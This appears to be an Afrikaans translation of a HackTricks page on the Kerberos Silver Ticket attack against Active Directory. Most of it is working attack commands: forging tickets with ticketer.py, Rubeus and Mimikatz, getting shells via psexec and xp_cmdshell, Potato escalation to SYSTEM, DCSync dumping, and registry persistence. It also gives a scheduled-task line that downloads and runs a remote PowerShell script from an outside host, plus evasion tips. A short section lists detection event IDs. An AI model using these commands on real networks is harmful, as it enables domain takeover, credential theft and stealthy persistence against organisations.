# <span class="translation-source-anchor" id="silver-ticket"></span>Silwerkaartjie

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Silwerkaartjie

Die **Silwerkaartjie** -aanval behels die uitbuiting van dienstkaartjies in Active Directory (AD)-omgewings. Hierdie metode berus op die **verkryging van die NTLM-hash van ’n diensrekening**, soos ’n rekenaarrekening, om ’n Ticket Granting Service (TGS)-kaartjie te vervals. Met hierdie vervalste kaartjie kan ’n aanvaller toegang tot spesifieke dienste op die netwerk verkry en **enige gebruiker naboots**, gewoonlik met die doel om administratiewe voorregte te verkry. Daar word beklemtoon dat die gebruik van AES-sleutels om kaartjies te vervals veiliger en moeiliker opspoorbaar is.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Silwerkaartjies is moeiliker opspoorbaar as Goue kaartjies omdat hulle slegs die **hash van die diensrekening** vereis, nie die krbtgt-rekening nie. Hulle is egter beperk tot die spesifieke diens wat geteiken word. Boonop, om bloot ’n gebruiker se wagwoord te steel.
Verder, as jy die **wagwoord van ’n rekening met ’n SPN** kompromitteer, kan jy daardie wagwoord gebruik om ’n Silwerkaartjie te skep wat enige gebruiker by daardie diens naboots.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Moderne Kerberos-veranderinge (domeine wat slegs AES gebruik)

- Windows-opdaterings wat vanaf **8 November 2022 (KB5021131)** begin het, stel dienstkaartjies by verstek op **AES-sessiesleutels** wanneer dit moontlik is, en faseer RC4 uit. Daar word verwag dat RC4 op domeinbeheerders teen middel 2026 **by verstek gedeaktiveer sal wees**. Daarom misluk die gebruik van NTLM/RC4-hashes vir silwerkaartjies al hoe meer met `KRB_AP_ERR_MODIFIED`. Onttrek altyd **AES-sleutels** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) vir die teikendiensrekening.<sup>[[5]](#references)</sup>
- As `msDS-SupportedEncryptionTypes` vir die diensrekening tot AES beperk is, moet jy met `/aes256` of `-aesKey` vervals; RC4 (`/rc4` of `-nthash`) sal nie werk nie, selfs al het jy die NTLM-hash.<sup>[[6]](#references)</sup>
- gMSA-/rekenaarrekeninge roteer elke 30 dae; stort die **huidige AES-sleutel** uit LSASS, Secretsdump/NTDS of DCsync voordat jy vervals.
- OPSEC: die verstekleeftyd van kaartjies in nutsmiddels is dikwels **10 jaar**; stel realistiese tydsduur (bv. `-duration 600` minute) in om opsporing weens abnormale leeftye te vermy.<sup>[[6]](#references)</sup>

Vir die skep van kaartjies word verskillende nutsmiddels gebruik, afhangend van die bedryfstelsel:

### <span class="translation-source-anchor" id="on-linux"></span>Op Linux

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>Op Windows

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

Die CIFS-diens word as ’n algemene teiken uitgelig om toegang tot die slagoffer se lêerstelsel te verkry, maar ander dienste soos HOST en RPCSS kan ook vir take en WMI-navrae uitgebuit word.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>Voorbeeld: MSSQL-diens (MSSQLSvc) + Potato tot SYSTEM

As jy die NTLM-hash (of AES-sleutel) het vir die rekening wat ’n **geregistreerde, presiese SQL-diens-SPN** besit, kan daardie diens ’n vervalste dienstkaartjie aanvaar. Die diensklas en gasheernaam in die kaartjie moet met die werklike SPN ooreenstem; moenie aanvaar dat elke installasie `MSSQLSvc/` gebruik nie. Die opgegewe identiteit moet ook aan ’n SQL-aanmelding gekoppel wees met die nodige toestemmings om `xp_cmdshell` te aktiveer en uit te voer. Suksesvolle `xp_cmdshell`-opdragte loop onder die SQL-diensproses se identiteit (of ’n opgestelde instaanrekening vir oproepers wat nie sysadmin is nie). Inspekteer daardie **prosesbewysstuk** vir geaktiveerde `SeImpersonatePrivilege` voordat jy ’n aparte Potato-roete oorweeg; ’n dienskonfigurasie of SPN alleen bewys dit nie.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- As die resulterende konteks SeImpersonatePrivilege het (dikwels die geval met diensrekeninge), gebruik ’n Potato-variant om SYSTEM te verkry:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

Meer besonderhede oor die misbruik van MSSQL en die aktivering van xp_cmdshell:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Oorsig van Potato-tegnieke:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>Beskikbare dienste

| Dienssoort                               | Diens-Silver-Tickets                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>GASHEER</p><p>RPCSS</p>                                                    |
| PowerShell-afstandbestuur                        | <p>HOST</p><p>HTTP</p><p>Afhangend van die bedryfstelsel ook:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>Soms kan jy net vra vir: WINRM</p> |
| Geskeduleerde take                            | GASHEER                                                                       |
| Windows-lêerdeling, ook psexec            | CIFS                                                                       |
| LDAP-bewerkings, insluitend DCSync           | LDAP                                                                       |
| Windows-nutsgoed vir afstandbedieneradministrasie | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Goue kaartjies                             | krbtgt                                                                     |

Met **Rubeus** kan jy **al hierdie kaartjies aanvra** deur die parameter te gebruik:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>Silwerkaartjies-gebeurtenis-ID’s

- 4624: Rekeningaanmelding
- 4634: Rekening afgemeld
- 4672: Administrateur-aanmelding
- **Geen voorafgaande 4768/4769 op die DC** vir dieselfde kliënt/diens is ’n algemene aanduiding dat ’n vervalste TGS direk aan die diens voorgelê word.
- ’n Abnormaal lang kaartjie-leeftyd of onverwagte enkripsietipe (RC4 wanneer die domein AES afdwing) staan ook uit in 4769/4624-data.

## <span class="translation-source-anchor" id="persistence"></span>Volharding

Om te voorkom dat masjiene hul wagwoord elke 30 dae verander, stel `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` in, of jy kan `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` stel op ’n waarde groter as 30 dae om die rotasietydperk aan te dui waarna die masjien se wagwoord verander moet word.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>Misbruik van dienskaartjies

In die volgende voorbeelde kan ons ons voorstel dat die kaartjie verkry is deur die administrateurrekening na te boots.

### CIFS

Met hierdie kaartjie sal jy toegang tot die `C$`- en `ADMIN$`-vouers via **SMB** hê (indien hulle blootgestel is) en lêers na ’n deel van die afgeleë lêerstelsel kan kopieer deur iets soos die volgende te doen:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

Jy sal ook ’n dop binne die gasheer kan verkry of arbitrêre opdragte kan uitvoer met **psexec**:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>GASHEER

Met hierdie toestemming kan jy geskeduleerde take op afgeleë rekenaars skep en arbitrêre opdragte uitvoer:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>GASHEER + RPCSS

Met hierdie kaartjies kan jy **WMI op die slagofferstelsel uitvoer**:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

Vind **meer inligting oor wmiexec** op die volgende bladsy:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>GASHEER + WSMAN (WINRM)

Met winrm-toegang tot ’n rekenaar kan jy **toegang daartoe kry** en selfs ’n PowerShell kry:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

Besoek die volgende bladsy om **meer maniere te leer om met winrm aan ’n afgeleë gasheer te koppel**:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> Let daarop dat **winrm aktief moet wees en moet luister** op die afgeleë rekenaar om toegang daartoe te verkry.

### LDAP

Met hierdie voorreg kan jy die DC-databasis met **DCSync** uitdump:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**Kom meer te wete oor DCSync** op die volgende bladsy:


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Kerberos: Silwerkaartjies - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): Hoe om Kerberos aan te val? - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [Masjienrekeningwagwoordproses - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf: Silwerkaartjie + Potato-pad](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131 Kerberos-verharding en RC4-veroudering](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Huidige opsies vir Impacket ticketer.py (AES/keytab/duur)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
